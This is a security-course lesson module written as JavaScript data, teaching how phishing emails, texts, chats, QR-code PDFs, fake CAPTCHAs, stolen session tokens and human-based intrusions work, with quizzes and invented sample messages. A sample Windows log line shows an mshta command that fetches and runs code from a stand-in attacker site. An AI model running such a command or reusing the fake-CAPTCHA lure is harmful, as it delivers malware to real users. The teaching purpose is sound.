// Lesson 2.3a: threat vectors in messages, images, files, browsers, and people. The message inspector is in fig-2-3a.js.
const C = { bait: '#d4890b', run: '#8e4ec6', loss: '#c8333b' };
const T = (cols, rows) => `<div class="scroll"><table class="t stk"><thead><tr>${cols.map(c => `<th>${c}</th>`).join('')}</tr></thead><tbody>${rows.map(r => `<tr>${r.map((x, i) => `<td${i ? ` data-l="${cols[i]}"` : ''}>${x}</td>`).join('')}</tr>`).join('')}</tbody></table></div>`;

const data = {
  start: {
    problem: 'The firewall of Birchline Books lets nobody in from the internet. Still, malware runs on Lena\'s laptop. No password was guessed and no flaw was used. How did it get past the firewall?',
    idea: 'Somebody <b>inside</b> brought it in. A firewall trusts what a user asks for. So most attacks use a road that is open anyway:',
    points: ['<b>A message</b> that somebody reads', '<b>A picture or file</b> that somebody opens', '<b>A web page</b> that somebody visits', '<b>A person</b> whom somebody believes'],
    know: ['Name the vector of an attack from a short report', 'Find the signs in an email, a text, a chat, a PDF, and a web page', 'Explain why a fake CAPTCHA needs no flaw at all', 'Say why a stolen session token beats a password and MFA', 'Choose a defense that fits each vector'],
  },
  askApt: {
    q: 'A group has been inside a network for seven months. It could have encrypted everything on day one. Why does it <b>wait</b>?',
    o: [
      ['It does not know how to encrypt files', false, 'It is skilled enough to stay hidden for months. What would happen on the day it encrypts something?'],
      ['It wants to keep reading, and noise would end that', true, 'The access is worth more than one big blow. So it moves slowly, sends little, and comes back when it is thrown out. That is the word <b>persistent</b>.'],
      ['It waits until the logs are deleted', false, 'Old logs do disappear, and that helps. But what does it do in all these months?'],
      ['It has to wait for a flaw in the backup', false, 'It is already inside. Think about what it wants: a payment, or something else?'],
    ],
  },
  askLock: {
    q: 'Sam gets a message with a <b>lock symbol</b>: the chat is encrypted from end to end. The sender claims to be the bank. What does the lock tell Sam?',
    o: [
      ['That the message really comes from the bank', false, 'Two strangers can encrypt their chat as well. What exactly is protected?'],
      ['That the link in the message is safe', false, 'Nobody has checked the link. What does encryption do with a lie?'],
      ['That the phone has no malware', false, 'The lock is about the way between two phones. What does it leave open?'],
      ['That nobody can read it on the way, and nothing about the sender', true, 'Encryption protects the road, not the honesty of the person at the end. A fraud can be perfectly encrypted.'],
    ],
  },
  captcha: {
    title: 'The fake CAPTCHA, step by step',
    intro: 'Lena reads an article on a real news site that was hacked. The page asks for a quick check. Watch who starts each conversation.',
    vb: [700, 300],
    nodes: [
      { id: 'pc', x: 110, y: 160, label: 'WS-SALES-03', sub: '10.20.5.22' }, { id: 'fw', x: 340, y: 160, label: 'fw01' },
      { id: 'site', x: 570, y: 70, label: 'Hacked news site', sub: '198.51.100.90' }, { id: 'bad', x: 570, y: 250, label: 'Attacker', sub: '203.0.113.71' },
    ],
    edges: [['pc', 'fw'], ['fw', 'site'], ['fw', 'bad']],
    mobile: { vb: [330, 380], pos: { site: [90, 45], bad: [250, 45], fw: [165, 190], pc: [165, 330] } },
    steps: [
      { ph: 'Bait', color: C.bait, path: ['pc', 'fw', 'site'], l: 'Open article', t: 'Lena opens an article. That is normal web traffic, so the firewall allows it.' },
      { ph: 'Bait', color: C.bait, path: ['site', 'fw', 'pc'], l: 'Fake check', t: 'The page answers with "Prove that you are human". When Lena ticks the box, a script puts a command into the <b>clipboard</b>.' },
      { ph: 'Execution', color: C.run, path: ['pc', 'fw', 'bad'], l: 'Fetch file', t: 'The page says: press Windows + R, then Ctrl + V, then Enter. So <b>Lena</b> starts the command, and a built-in Windows tool goes to fetch a file.', subs: { pc: '!runs a command' } },
      { ph: 'Execution', color: C.run, path: ['bad', 'fw', 'pc'], l: 'Malware', t: 'The file comes back as a <b>reply</b>, so the firewall lets it in. No macro, no attachment, and no flaw was needed.', subs: { pc: '!infected' } },
      { ph: 'Loss', color: C.loss, path: ['pc', 'fw', 'bad'], l: 'Passwords, cookies', t: 'The malware collects saved passwords and cookies from the browser and sends them out.' },
      { ph: 'Loss', color: C.loss, path: ['bad', 'fw', 'pc'], l: 'Received', t: 'Only a short confirmation comes back. The black window was open for less than a second.' },
    ],
  },
  example: {
    title: 'A harmless looking offer', q: 'Marcus gets an offer from an unknown company, <code>offer.rtf</code>. Marcus knows that RTF files can\'t hold macros. This case is made up.',
    rows: [
      ['The file ends in <b>.rtf</b>, not in .docm.', 'No macros is right. But that is only <b>one</b> way to hide something in a document.', 'Do not call it safe yet. What else can a document do?'],
      ['The log, two seconds later:<br><code>WINWORD.EXE connect 203.0.113.80:443</code>', ['Word opened a line to an unknown address.', 'An offer that is only text needs no internet'], 'Treat the file as an attack.'],
      ['No warning appeared on the screen.', 'The document loaded a part from outside by itself. A flaw in an old Word version can do the rest.', '<b>Take the PC off the network</b>, keep the file, tell security. Then patch Word and block RTF at the mail gateway.'],
    ],
    end: 'the file type is a hint. What the program <b>does</b> after opening is the evidence.',
  },
  msgs: {
    title: 'Inspect the message', end: 'All messages are made up. Parts with a dashed line can be tapped. Not every one of them is a sign.',
    msgs: [
      { id: '23a-mail', t: 'Email', kind: 'Email to Dana', q: 'Dana forwards this email to the help desk. <b>Tap everything that gives it away.</b>',
        rows: [['From', ['Parcels Inc', 'service@parcels-refund.example']], ['Date', ['Mon, Dec 14, 2026, 10:12']], ['Subject', ['Refund for shipment 5521']], ['File', ['Refund_5521.docm']],
          ['', ['Your refund of $212 is ready.', 'Open the document and select Enable content to see it.']], ['', ['The refund ends today at 5 pm.', 'Your Parcels Inc team']]],
        signs: [
          ['service@parcels-refund.example', 'Birchline knows Parcels Inc as parcels.example. Compare.', 'Another domain. Anybody can register a name that <b>contains</b> a known one.'],
          ['Refund_5521.docm', 'Look at the last letter of the file name.', 'The m stands for <b>macro</b>: this Word file can carry a small program.'],
          ['Open the document and select Enable content to see it.', 'Why would a reader have to switch something on?', 'Office blocks macros in files from the internet. The text wants Dana to remove that protection.'],
          ['The refund ends today at 5 pm.', 'What is this sentence supposed to do to Dana?', 'Hurry. Who hurries does not call Parcels Inc to ask.'],
        ],
        fine: { 'Mon, Dec 14, 2026, 10:12': 'A Monday morning is a normal time for this. A strange hour can be a sign, but not this one.', 'Your Parcels Inc team': 'A normal closing. It proves nothing, neither good nor bad.' },
        note: 'Vector: <b>email with an attachment</b>, embedded macros. The false domain is the strongest sign, because the other three can also appear in clumsy but real mail. Report it and do not open it.' },
      { id: '23a-sms', t: 'Text', kind: 'Text message on Lena\'s phone', q: 'Lena gets this text on a private phone. <b>Which parts are signs?</b>',
        rows: [['From', ['Birchline IT']], ['Time', ['Today, 14:02']], ['', ['Hi Lena,', 'your work password ends in one hour.']], ['', ['Keep it here:', 'https://short.example/x7k2']], ['', ['Then reply with the 6-digit code that we sent you.']]],
        signs: [
          ['Birchline IT', 'Who decides which name a text shows?', 'The <b>sender</b> chooses the name in a text message. It can be false, and no company filter looks at it.'],
          ['your work password ends in one hour.', 'How much time does Lena have to think?', 'A threat with a very short deadline. Real systems warn days before.'],
          ['https://short.example/x7k2', 'Can you see where this leads?', 'A short link hides the real target. Go to the site yourself instead.'],
          ['Then reply with the 6-digit code that we sent you.', 'Who needs this code to sign in as Lena?', 'The attacker already has the password and now needs the second factor. <b>Nobody</b> from IT asks for a code.'],
        ],
        fine: { 'Hi Lena,': 'Knowing a first name is easy. But a name in the greeting is not a sign of an attack.', 'Today, 14:02': 'An ordinary time during work.' },
        note: 'Vector: <b>SMS</b>. It reaches a phone that the company does not protect. If Lena has sent the code: change the password, end all sessions, and check the MFA settings.' },
      { id: '23a-chat', t: 'Chat', kind: 'Team chat with Sam', q: 'Sam gets a chat in the tool that the whole company uses. <b>Which parts are signs?</b>',
        rows: [['Name', ['IT Support', '(External)']], ['Time', ['Today, 10:31']], ['', ['Good morning, Sam.', 'We see a virus on your PC.']], ['', ['Please start Quick Assist and type in the code 482913.']], ['', ['Do not tell anybody, or the virus will spread.']]],
        signs: [
          ['(External)', 'Where does Omar\'s real help desk sit?', 'The label means: this account belongs to <b>another</b> company. A name like IT Support can be chosen freely.'],
          ['Please start Quick Assist and type in the code 482913.', 'What does this code connect Sam to?', 'Quick Assist is a real Windows tool for remote help. The code connects Sam to the <b>stranger</b>, who can then see and control the PC.'],
          ['Do not tell anybody, or the virus will spread.', 'Why should Sam stay silent?', 'One question to a colleague would end the fraud. A virus does not spread by talking.'],
        ],
        fine: { 'Good morning, Sam.': 'A friendly greeting, nothing more.', 'Today, 10:31': 'An ordinary time during work.' },
        note: 'Vector: <b>collaboration tool</b>. People trust a chat more than an email, because it feels internal. The company can limit who from outside may write to staff. Sam calls Omar on the known number.' },
      { id: '23a-page', t: 'Web page', kind: 'Web page in Lena\'s browser', q: 'This page opens after a search. <b>Which parts are signs?</b>',
        rows: [['Address', ['https://', 'verify-reader.example/check']], ['', ['[x]', 'I am not a robot']], ['', ['One more step to prove that you are human:']], ['', ['1. Press Windows + R']], ['', ['2. Press Ctrl + V']], ['', ['3. Press Enter']]],
        signs: [
          ['1. Press Windows + R', 'What opens with this key?', 'This opens the <b>Run</b> box of Windows, which starts programs. No check on a website needs that.'],
          ['2. Press Ctrl + V', 'Lena has copied nothing. So what will be pasted?', 'The page has put a <b>command</b> into the clipboard when Lena ticked the box.'],
          ['3. Press Enter', 'Who starts the command in the end?', 'With this, <b>Lena</b> starts the command. The user runs it, so many filters see nothing wrong.'],
        ],
        fine: { 'I am not a robot': 'A box like this is common on real sites. What comes after it matters.', 'https://': 'It protects the way to this site. But it does not say that the site is honest, so it is no sign in either direction.' },
        note: 'Vector: <b>image-based, CAPTCHA</b>. A real CAPTCHA never asks you to run something. If somebody has done it: network off, tell security, change passwords from another device, end all sessions.' },
      { id: '23a-qr', t: 'PDF', kind: 'PDF file, sent to Theo', q: 'Theo gets a PDF about a pay raise. The camera of the phone shows the address in the code. <b>Which parts are signs?</b>',
        rows: [['File', ['Salary_2027.pdf']], ['Page', ['1 of 1']], ['', ['Your new salary is ready.', 'Scan the code with your private phone.']], ['Code', ['https://birchline-payroll.example/login']], ['', ['Sign in with your work password to see the amount.']], ['', ['Human Resources']]],
        signs: [
          ['Scan the code with your private phone.', 'Which protection does a private phone not have?', 'The laptop has a web filter and EDR. The private phone has neither, so the code moves Theo <b>out of the protection</b>.'],
          ['https://birchline-payroll.example/login', 'The company\'s domain is birchline.example.', 'A different domain. A code hides the address, so look at the preview before you open it.'],
          ['Sign in with your work password to see the amount.', 'What does the page get out of this?', 'The page collects the password. HR would put a letter in the usual place.'],
        ],
        fine: { '1 of 1': 'Short documents are normal.', 'Human Resources': 'A department name is easy to type. It proves nothing, and it is not wrong either.' },
        note: 'Vector: <b>PDF with a QR code</b>. The email filter saw a picture and no link. A PDF is seldom dangerous by itself. It carries the way to a false sign-in page.' },
      { id: '23a-real', t: 'Another email', kind: 'Email to everybody', q: 'Omar has become careful and asks about this one, too. <b>What do you say?</b>',
        rows: [['From', ['Grace Lin', 'grace.lin@birchline.example']], ['Date', ['Thu, Dec 17, 2026, 09:20']], ['Subject', ['Office closed on December 24']], ['File', ['None']], ['', ['The office is closed on December 24.', 'The stores are open until 2 pm.']], ['', ['The plan is on the HR page, as always.']]],
        signs: [],
        calm: [
          ['Compare the address with those in the other messages.', 'birchline.example is the company\'s own domain, and Grace works in HR.'],
          ['What does the message want from you?', 'Nothing. No file, no link, no password, no code.'],
          ['Does it put you under pressure?', 'No. It comes a week early, and nobody has to hurry or keep a secret.'],
        ],
        fine: { 'grace.lin@birchline.example': 'This is the right domain and the right person. Compare it with the addresses of the other messages.', 'The plan is on the HR page, as always.': 'No link, no hurry, and no password. Grace names a place that everybody knows.', 'Office closed on December 24': 'A normal subject for a week before the holidays.' },
        note: 'Right domain, no file, no link, no hurry, and nobody has to do anything. People who doubt every message soon report none. So it matters to recognize the good ones, too.' },
    ],
  },
  token: {
    title: 'Why the attacker needs neither password nor code',
    intro: 'After the sign-in, the website does not ask for the password on every page. It hands out a session token and trusts whoever shows it.',
    lanes: ['Theo', 'Bank website', 'Attacker'], scen: [{ name: 'Token', steps: [
      { a: 0, b: 1, l: 'Password and code', t: 'Theo signs in as it should be, with MFA. Both factors are checked, once.' },
      { a: 1, b: 0, l: 'Session token in a cookie', t: 'The token says: this browser is signed in. The browser sends it along with every page.', s: 'Set-Cookie: session=8f3c...e1; Secure; HttpOnly' },
      { a: 0, b: 2, l: 'Copy of the cookie', t: 'Malware on Theo\'s laptop, or a bad browser extension, copies the cookie. Theo notices nothing.' },
      { a: 2, b: 1, l: 'The same token', t: 'The attacker puts the cookie into another browser and opens the site.' },
      { a: 1, b: 2, l: 'Welcome back, Theo', t: 'The website sees a valid token, so it asks for nothing. MFA was passed long ago.' },
    ] }],
  },
  askToken: {
    q: 'Theo\'s token was stolen. The help desk <b>changes the password</b> at once. An hour later, the attacker is still inside. Why?',
    o: [
      ['The new password was too weak', false, 'The attacker never needed the password. What do they show to the website?'],
      ['The token stays valid until it ends or somebody revokes it', true, 'On many sites, old sessions go on after a password change. So <b>end all sessions</b> as well, and clean the laptop before Theo signs in again.'],
      ['MFA was switched off by mistake', false, 'It worked at the sign-in. When does the website ask for it again?'],
      ['The attacker guessed the new password', false, 'That takes time and leaves failed sign-ins. Is there an easier way?'],
    ],
  },
  askBio: {
    q: 'Attackers steal a list of passwords and a store of <b>fingerprint data</b>. Why is the second loss harder to repair?',
    o: [
      ['Fingerprints are never stored in encrypted form', false, 'They can be, and they should be. What do you do with a password after it was stolen?'],
      ['A fingerprint opens more systems than a password', false, 'It can, but that depends on the systems. Look at what happens on the day after.'],
      ['A fingerprint can\'t be replaced', true, 'You can choose a new password in a minute, but not a new finger. So biometrics need a second factor and a check that a <b>living</b> person is there.'],
      ['A fingerprint can be guessed faster', false, 'Nobody guesses a fingerprint. Think about what "reset" would mean.'],
    ],
  },
  who: {
    title: 'Which human vector is it?', items: [
      { q: 'Somebody with a parcel and a uniform asks to be let in at the back door. No parcel company has sent anybody.', o: ['Impersonation', 'Contractor', 'Watering hole', 'Biometric'], a: 0, why: 'The person plays a role. Call the company on a number that you know.' },
      { q: 'A painter finished in June. In November, the painter\'s badge and Wi-Fi account still work.', o: ['Visitor', 'Contractor', 'Impersonation', 'Watering hole'], a: 1, why: 'Real access with a real reason, but nobody ended it. An end date from the start prevents this.' },
      { q: 'A guest waits alone in the meeting room and plugs a small box into the network socket.', o: ['Biometric', 'Watering hole', 'Visitor', 'Contractor'], a: 2, why: 'Short access and nobody beside them. Guests need an escort, and unused sockets should be off.' },
      { q: 'Attackers hack the website of a booksellers\' association, because many bookstores read it each week.', o: ['Impersonation', 'Visitor', 'Contractor', 'Watering hole'], a: 3, why: 'They wait at a place that the target visits anyway, like a hunter at the water.' },
      { q: 'A door opens for a printed photo of an employee\'s face.', o: ['Biometric', 'Visitor', 'Impersonation', 'Contractor'], a: 0, why: 'The check of the body was fooled. Good systems test whether the face is alive.' },
    ],
  },
  recall: { id: '23a', items: [
    ['Why does a firewall not stop most of these attacks?', 'A user starts the connection, by opening a mail, page, or file. The attack comes in as the answer to an allowed request.'],
    ['Why does the fake CAPTCHA get past many filters?', 'There is no attachment, no macro, and no flaw. The user starts a built-in Windows tool with a command from the clipboard.'],
    ['What do you do when a session token was stolen?', ['A new password is not enough:', 'End all sessions of the user', 'Then change the password', 'Clean the device that lost the token']],
    ['Phishing or watering hole: what is the difference?', 'In phishing, the attacker comes to the victim. At a watering hole, the attacker waits on a real site that the victim visits anyway.'],
    ['How do an APT and a state-sponsored actor belong together?', 'State-sponsored says who pays. APT says how they work: skilled, patient, and always back. Many state groups are both, but not all.'],
  ] },
};

export default {
  id: '2-3a', minutes: 45,
  summary: 'The ways in that need a human: messages, pictures, files, browsers, and people. You inspect six messages and find what gives them away.',
  data,
  widgets: { inspect: (el, d) => import('./fig-2-3a.js').then(m => m.inspect(el, d)) },
  sections: [
    { id: 'vector', title: 'A vector is a way in', covers: [0], html: `
<p class="lede">Three words describe every attack that follows. A parcel makes a good comparison.</p>
${T(['Word', 'Meaning', 'With a parcel'], [
  ['<b>Threat vector</b>', 'The way in', 'The mail slot'],
  ['<b>Payload</b>', 'What arrives and does the harm', 'What is in the parcel'],
  ['<b>Attack surface</b>', 'All possible ways in, added up', 'Every slot, door, and window'],
])}
<h3>The visitor who stays: APT</h3>
<p>CompTIA starts its list of vectors with the APT. It is a kind of attacker, and also the name for the long, quiet attack:</p>
${T(['Letter', 'Meaning', 'What you may notice'], [
  ['<b>Advanced</b>', 'Skilled, with money, and uses several vectors', 'Attacks that fit your company exactly'],
  ['<b>Persistent</b>', 'Stays for months, and comes back', 'Sign-ins at odd hours, small amounts of data at even intervals'],
  ['<b>Threat</b>', 'Has a goal, and adapts to your defense', 'Built-in tools instead of malware that a scanner knows'],
])}
<ul><li><b>Pattern:</b> get in, get a firm place, move from computer to computer, take data slowly.</li>
<li><b>Stops it:</b> separated networks, logs that are kept for long, MFA, and an active search for traces.</li></ul>
<div data-w="ask" data-d="askApt"></div>` },
    { id: 'message', title: 'Message-based', covers: [1], html: `
<p class="lede">Every kind of message can carry a lie. The difference is how much protection stands between the sender and the reader.</p>
${T(['Way', 'Why attackers like it', 'What stops it'], [
  ['<b>Email</b>', 'Reaches everybody. Links, files, a false sender', 'Filters, SPF, DKIM, and DMARC, a report button'],
  ['<b>SMS</b>', 'No company filter, sender name can be faked, never encrypted end to end', 'Do not follow links in texts. Open the site yourself'],
  ['<b>RCS</b>', 'The successor of SMS with pictures and brand names, so it can look official', 'The same. A lock means encrypted, not honest'],
  ['<b>Instant messaging</b>', 'Private apps that the company can\'t see', 'Rules on which apps are allowed for work'],
  ['<b>Collaboration tools</b>', 'Feel internal, but strangers can often write too', 'Limit outside contacts, and look for the label <b>External</b>'],
])}
<div data-w="ask" data-d="askLock"></div>` },
    { id: 'image', title: 'Image-based', covers: [2], html: `
<p class="lede">A filter reads text. So attackers put the dangerous part into something that only a human understands.</p>
${T(['Trick', 'How it works', 'What stops it'], [
  ['<b>QR codes</b>', 'Nobody can read the address by eye. The scan moves the victim to a phone without company protection', 'Look at the preview of the address. A mail filter that reads codes'],
  ['<b>Embedded content</b>', 'A link behind a picture, or a script inside an SVG image. A tiny picture reports that the mail was opened', 'Do not load outside pictures by itself. Block SVG files in mail'],
  ['<b>CAPTCHA</b>', 'A false "prove that you are human" page talks the user into running a command. Also called ClickFix', 'One rule for all: a real CAPTCHA never asks you to run something'],
])}
<div data-w="pflow" data-d="captcha"></div>
<h3>What it leaves behind</h3>
<p>This line is from the log of new programs, Windows event 4688:</p>
<pre class="code">EventID=4688 user=lena.ortiz
 parent=explorer.exe  process=mshta.exe
 cmd="mshta https://verify-reader.example/a"</pre>
<ul><li><b>The tool is real:</b> <code>mshta.exe</code> belongs to Windows. It can open a small program from a web address.</li>
<li><b>The parent tells the story:</b> <code>explorer.exe</code> is the desktop. So a <b>person</b> started it, and no other program.</li>
<li><b>More traces:</b> Windows keeps what was typed into the Run box in the registry, under <b>RunMRU</b>. <span class="tag">beyond</span></li></ul>` },
    { id: 'file', title: 'Attachment-based', covers: [3], html: `
<p class="lede">A document can be more than text. Ask what each type is able to <b>do</b> when it is opened.</p>
${T(['Type', 'The trick', 'The sign', 'What stops it'], [
  ['<b>Embedded macros</b>', 'A small program inside an Office file. The text begs for "Enable content"', 'Word starts PowerShell', 'Office blocks macros in files from the internet. Keep it that way'],
  ['<b>RTF documents</b>', 'No macros, so it seems safe. It can hold objects that use a flaw, or load a part from outside', 'Word connects to the internet right after opening', 'Patch Office, block RTF at the mail gateway'],
  ['<b>PDFs</b>', 'Mostly a link or a QR code to a false sign-in page. Seldom a script or a flaw', 'The PDF reader opens the browser on a new domain', 'Patch the reader, turn off its JavaScript, check links'],
])}
<div class="callout note"><b>One letter makes the difference</b> <code>.docx</code> can\'t hold macros. <code>.docm</code> can. Also <code>.xlsm</code> and the old <code>.doc</code> and <code>.xls</code> can.</div>
<div data-w="worked" data-d="example"></div>` },
    { id: 'inspect', title: 'Inspect six messages', covers: [1, 2, 3], html: `
<p class="lede">This is daily work at a help desk. Somebody asks: "Is this real?" You need the reasons, not only a feeling.</p>
${T(['Ask', 'Because'], [
  ['<b>Does the address belong to the sender?</b>', 'A name can be typed freely. A domain has an owner'],
  ['<b>What am I supposed to do?</b>', 'Every attack needs you: open, scan, sign in, run, or say a code'],
  ['<b>Why so fast, and why in secret?</b>', 'Time and one question to a colleague are the best protection'],
])}
<div data-w="inspect" data-d="msgs"></div>` },
    { id: 'browser', title: 'Browser-based', covers: [4], html: `
<p class="lede">For many people, the browser <b>is</b> the workplace. It holds the passwords and proves to every site who they are.</p>
${T(['Part', 'What goes wrong', 'What stops it'], [
  ['<b>Extensions</b>', 'Many may read every page. A good one can be sold, and the next update is bad', 'A list of allowed extensions'],
  ['<b>JavaScript</b>', 'Every site runs its code in your browser. On a hacked shop, it copies card numbers from the form', 'A patched browser. The site owner limits which scripts may run'],
  ['<b>Password managers</b>', 'Malware collects passwords that are saved in the browser. A weak main password opens everything', 'A separate manager with MFA. Still much better than one password for all'],
  ['<b>Cookies</b>', 'Small pieces of data that a site stores in the browser. Some of them hold the sign-in', 'Site settings: <code>Secure</code> (only on encrypted pages), <code>HttpOnly</code> (scripts can\'t read it), <code>SameSite</code> (limits use from other sites)'],
  ['<b>Session tokens</b>', 'The value that proves "already signed in", often kept in a cookie. Whoever has it <b>is</b> you', 'Short life, bound to one device, end sessions after a theft'],
])}
<div class="callout note"><b>A password manager also protects</b> It fills in the password only on the right domain. When it stays silent on a sign-in page, look at the address.</div>
<div data-w="ladder" data-d="token"></div>
<p>In the log, one token suddenly has two homes:</p>
<pre class="code">09:02 user=theo.novak token=..7f ip=192.0.2.14   Windows
09:09 user=theo.novak token=..7f ip=203.0.113.88 Linux</pre>
<div data-w="ask" data-d="askToken"></div>` },
    { id: 'human', title: 'Human-based', covers: [5], html: `
<p class="lede">The last way in is a person who is believed, or let in, without a check.</p>
${T(['Vector', 'What happens', 'What stops it'], [
  ['<b>Impersonation</b>', 'Somebody plays a role: IT, the boss, a courier', 'Call back on a number that you already have'],
  ['<b>Contractor</b>', 'Real access for a long time, with fewer checks. The account is never closed', 'One responsible employee, an end date, few permissions'],
  ['<b>Visitor</b>', 'Short access. Alone for a minute, next to an open network socket', 'Sign in, badge, escort'],
  ['<b>Biometric</b>', 'A photo, a copied print, or a cloned voice fools the check', 'A test for a living person, and a second factor'],
  ['<b>Watering hole</b>', 'A site that the target group visits often is infected', 'Patched browsers, web filter'],
])}
<div data-w="ask" data-d="askBio"></div>
<div data-w="pick" data-d="who"></div>
<div class="callout trap"><b>Exam trap</b> A watering hole is a <b>real</b> site that was hacked. A false site with a similar name is typosquatting.</div>` },
  ],
  traps: [
    'APT stands with the vectors in CompTIA\'s list, not with the actors.',
    'HTTPS and a lock protect the way. They say nothing about the honesty of the site.',
    'RTF can\'t hold macros, but it can still attack.',
    'A real CAPTCHA never asks you to press Windows + R.',
    'A stolen session token works without password and without MFA.',
    'After a token theft, end the sessions. A new password alone may not help.',
    'A watering hole is a real site. Phishing brings the bait to the victim.',
    'A fingerprint can\'t be changed after a theft.',
  ],
  cards: [
    ['What is a threat vector?', 'The way that an attacker uses to get in.'],
    ['What is an attack surface?', 'All possible ways in, added up.'],
    ['What do the three words in APT mean?', 'Advanced: skilled. Persistent: stays and comes back. Threat: has a goal.'],
    ['Name five message-based vectors.', 'Email, SMS, RCS, instant messaging, and collaboration tools.'],
    ['What is RCS?', 'The successor of SMS, with pictures, brand names, and read receipts.'],
    ['Why is a QR code useful for attackers?', 'Nobody can read the address by eye, and the scan moves the victim to an unprotected phone.'],
    ['What is embedded content in an image-based attack?', 'Something hidden in or behind a picture, such as a link or a script.'],
    ['How does a fake CAPTCHA attack work?', 'The page copies a command to the clipboard and tells the user to run it with Windows + R, Ctrl + V, Enter.'],
    ['What is a macro?', 'A small program inside an Office document.'],
    ['Which log line is typical for a bad macro?', 'Word or Excel starts PowerShell or another command tool.'],
    ['Why can an RTF file be dangerous without macros?', 'It can hold objects that use a flaw in Word, or load a part from outside.'],
    ['What do bad PDFs contain most often?', 'A link or QR code to a false sign-in page.'],
    ['Why are browser extensions a risk?', 'Many may read every page, and an update can turn a good one bad.'],
    ['What is a cookie?', 'A small piece of data that a website stores in the browser.'],
    ['What is a session token?', 'The value that proves that a user is already signed in.'],
    ['Why does MFA not stop a stolen session token?', 'MFA is checked at the sign-in. The token is given out after that.'],
    ['What does JavaScript on a hacked shop often do?', 'It copies card data from the payment form.'],
    ['What is a watering hole attack?', 'Attackers infect a real website that their target group visits often.'],
    ['Why are contractors a vector?', 'They have real access, often with fewer checks, and their accounts stay open after the job.'],
    ['How do you check a caller who claims to be from IT?', 'Hang up, and call back on a number that you already have.'],
    ['What protects a face or fingerprint check from copies?', 'A test that a living person is there, and a second factor.'],
    ['What does the label "External" in a team chat mean?', 'The account belongs to another company, whatever its name says.'],
  ],
  quiz: [
    { q: 'A user reports: "A website asked me to press Windows + R and paste something to prove that I am human." Which vector was used?', o: ['Watering hole with a macro', 'Image-based, fake CAPTCHA', 'Attachment-based, RTF', 'Collaboration tool'], a: 1, why: 'The false check talks the user into running a command. No file was attached, and no macro was involved.' },
    { q: 'What did this workstation most likely open?', x: '10:14:02 outlook.exe -> winword.exe\n10:14:09 winword.exe -> powershell.exe\n          args="-w hidden ..."', o: ['A document with a macro', 'A PDF with a link', 'A web page with a cookie', 'A picture with a tracking pixel'], a: 0, why: 'Word started a hidden PowerShell, which is typical for a macro. A PDF link would open the browser.' },
    { q: 'A company resets a user\'s password after a cookie theft. The attacker keeps working in the user\'s mailbox. What was forgotten?', o: ['A longer password', 'A new MFA device', 'Ending the active sessions', 'A scan of the mailbox'], a: 2, why: 'The stolen token stays valid until it is revoked. The attacker never needed password or MFA.' },
    { q: 'Members of a dental association get infected after they visit the association\'s own website. What is this called?', o: ['Impersonation', 'Spear phishing', 'Quishing', 'A watering hole'], a: 3, why: 'A real site that the target group visits was hacked. In spear phishing, a message would go to the victims.' },
    { q: 'Employees get chat messages from "Help Desk" in the company\'s collaboration tool. The sender belongs to another organization. Which measure helps most?', o: ['Limit who may write from outside', 'Turn on SPF for the company\'s mail domain', 'Block macros from the internet', 'Use longer passwords'], a: 0, why: 'The message came through the chat, so its outside access must be limited. SPF checks only email.' },
    { q: 'Why do attackers send a QR code and not a normal link in an email?', o: ['It makes the email smaller, so it arrives faster', 'It works without a connection to the internet', 'It is encrypted by the phone that scans it', 'It hides the address and moves to a phone'], a: 3, why: 'A mail filter may see only a picture. And the phone is often outside the company\'s protection.' },
    { q: 'What does this log show?', x: '08:58 user=kim token=..a9 ip=192.0.2.30\n      device=Windows\n09:03 user=kim token=..a9 ip=198.51.100.7\n      device=Linux', o: ['A user who has a new laptop', 'A stolen session token', 'A brute force attack', 'A failed sign-in with MFA'], a: 1, why: 'The same token appears on another system and address after five minutes. A new laptop would sign in and get a token of its own.' },
    { q: 'A mail gateway blocks all Office files with macros. An RTF file still infects a PC. What is the best explanation?', o: ['RTF files always hold macros', 'The user has typed a password into the file', 'The file used a flaw in the program', 'RTF files can\'t be scanned at all'], a: 2, why: 'RTF can carry objects that use a flaw, or load content from outside. It can\'t hold macros.' },
    { q: 'An attacker stays hidden in a research institute for a year, returns after each cleanup, and copies data slowly. Which term fits best?', o: ['Advanced persistent threat', 'Unskilled attacker', 'Watering hole', 'Session token'], a: 0, why: 'Skill, patience, and returning again are exactly the three words. A watering hole is one possible way in.' },
    { q: 'A cleaner\'s contract ended in spring. In fall, the cleaner\'s badge is used at night. What would have prevented this best?', o: ['A camera at the door', 'A longer badge number', 'A second lock on the door', 'An end date for the badge'], a: 3, why: 'Access for contractors should end by itself with the contract. A camera shows it only afterward.' },
    { q: 'A popular browser extension is sold to a new owner. After an update, it reads all web forms. Which control fits best?', o: ['Security training for all users', 'A list of allowed extensions', 'A stronger Wi-Fi password', 'A backup of the browser'], a: 1, why: 'The company decides which extensions may run, and can remove one centrally. Users could not see that the update was bad.' },
    { q: 'A user sees a lock and "https://" on a sign-in page and trusts it. What is wrong with that?', o: ['A lock is shown only on false pages', 'The lock only means that somebody has signed in', 'The lock says nothing about who runs the page', 'Sign-in pages may not use HTTPS'], a: 2, why: 'HTTPS protects the connection. Attackers can get a certificate for their own false domain as well.' },
    { q: 'Which two are signs that a text message is an attack?', o: ['It asks for a code that was just sent to you', 'It was sent during the day', 'It hides its target behind a short link', 'It contains your first name', 'It is only one sentence long'], a: [0, 2], why: 'Codes are never for others, and a short link hides the real address. Time, name, and length prove nothing.' },
    { q: 'A door system accepts a printed photo of an employee. What should be added?', o: ['A better picture in the database', 'A check that a living person is there', 'A second camera with the same software', 'A larger screen at the door'], a: 1, why: 'A liveness check rejects photos and masks. The same software twice makes the same mistake twice.' },
    { q: 'Somebody calls, claims to be the bank, and asks for a payment to be confirmed. What is the best next step?', o: ['Call the bank on a number that you already have', 'Ask the caller for a name and note it', 'Send the confirmation by email instead', 'Check whether the number on the display is local'], a: 0, why: 'Only a number from your own records leads to the real bank. A display can be faked, and names can be invented.' },
    { q: 'Which attack uses the trust that people have in a brand name and logo inside a phone message?', o: ['An SQL injection', 'A stolen cookie', 'A false RCS message', 'A watering hole'], a: 2, why: 'RCS can show names, logos, and pictures, so a false message looks official. The lock in it means only that it is encrypted.' },
  ],
};
